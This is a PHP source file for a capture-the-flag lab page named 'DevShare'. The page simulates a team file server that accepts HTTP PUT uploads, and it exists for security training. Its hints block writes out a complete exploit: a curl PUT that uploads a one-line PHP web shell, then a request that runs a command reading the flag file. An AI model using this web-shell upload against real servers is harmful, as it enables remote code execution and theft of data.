<?php
require __DIR__.'/../lib.php';
$slug = 'putdav';
$dir  = __DIR__.'/files';
$files = is_dir($dir) ? array_values(array_filter(scandir($dir), fn($f)=>$f[0]!=='.')) : [];

$css = ':root{--accent:#818cf8;--accent-d:#4c54c0}'
     . '.term{background:#0a0b1e;border:1px solid var(--border);border-radius:10px;padding:12px 14px;margin:14px 0;font-family:ui-monospace,monospace;font-size:12.5px;line-height:1.7}'
     . '.term .p{color:#818cf8}.term .o{color:var(--muted)}.term .k{color:#a5f3d0}';
doc_open('DevShare', $css);
?>
<div class="lab">
  <div class="scene">
    <svg viewBox="0 0 1040 160" width="100%" height="160" preserveAspectRatio="xMidYMid slice">
      <rect width="1040" height="160" fill="#0f1030"/>
      <?php $names=['app.js','main.go','index.ts','build.sh','deploy','api.py','vite.cfg','db.sql','web.conf','auth.rs'];
      for($i=0;$i<10;$i++){ $x=36+$i*100; ?>
      <g transform="translate(<?=$x?>,36)">
        <rect x="0" y="0" width="72" height="88" rx="7" fill="#171a44" stroke="#4c54c0"/>
        <path d="M46 0 h26 v26 Z" fill="#242a66"/>
        <text x="12" y="30" fill="#818cf8" font-family="monospace" font-size="13">&lt;/&gt;</text>
        <?php for($k=0;$k<3;$k++){ ?><rect x="12" y="<?=44+$k*11?>" width="<?=48-$k*8?>" height="5" rx="2" fill="#242a66"/><?php } ?>
        <text x="36" y="104" text-anchor="middle" fill="#6a72c4" font-family="monospace" font-size="8"><?=$names[$i]?></text>
      </g>
      <?php } ?>
    </svg>
  </div>

  <div class="app">
    <div class="apphead">
      <div class="logo">⇪</div>
      <div><h1>DevShare</h1><div class="tagline">team file server · WebDAV uploads enabled</div></div>
      <span class="state <?=is_solved($slug)?'solved':''?>"><?=is_solved($slug)?'solved ✓':'unsolved'?></span>
    </div>

    <?=objective('This server lets the team push files straight to <code>/u_putdav/files/</code>. Push your own, run it, and read <code>/flags/putdav.flag</code>.')?>

    <div class="pathbox">
      <div class="row"><span class="k">Upload target</span><span class="v">http://127.0.0.1:8080/u_putdav/<b>files/</b>&lt;name&gt;</span></div>
      <div class="row"><span class="k">Methods</span><span class="v">GET, <b>PUT</b> (no form — upload with the HTTP method itself)</span></div>
    </div>

    <div class="term">
      <div><span class="p">$</span> curl -X OPTIONS -i http://127.0.0.1:8080/u_putdav/files/</div>
      <div class="o">HTTP/1.1 200 OK</div>
      <div class="o">Allow: OPTIONS, GET, HEAD, POST, <span class="k">PUT</span></div>
    </div>

    <div class="files">
      <?php foreach($files as $f): ?>
      <div class="f"><span class="fi">📁</span><span class="fn"><?=htmlspecialchars($f)?></span><span class="fs">—</span></div>
      <?php endforeach; ?>
    </div>

    <?=hints_block([
      'There is no upload form here on purpose. Ask the server which methods it allows: <code>curl -X OPTIONS -i http://127.0.0.1:8080/u_putdav/files/</code>.',
      'PUT writes the request body to whatever path you target — including a <code>.php</code> file that will then execute.',
      '<code>curl -X PUT --data-binary \'&lt;?php system($_GET["cmd"]);?&gt;\' http://127.0.0.1:8080/u_putdav/files/shell.php</code> then <code>/u_putdav/files/shell.php?cmd=cat /flags/putdav.flag</code>.',
    ])?>

    <?=submit_form($slug)?>
    <a class="back" href="/">← all labs</a>
  </div>
</div>
<?php doc_close();
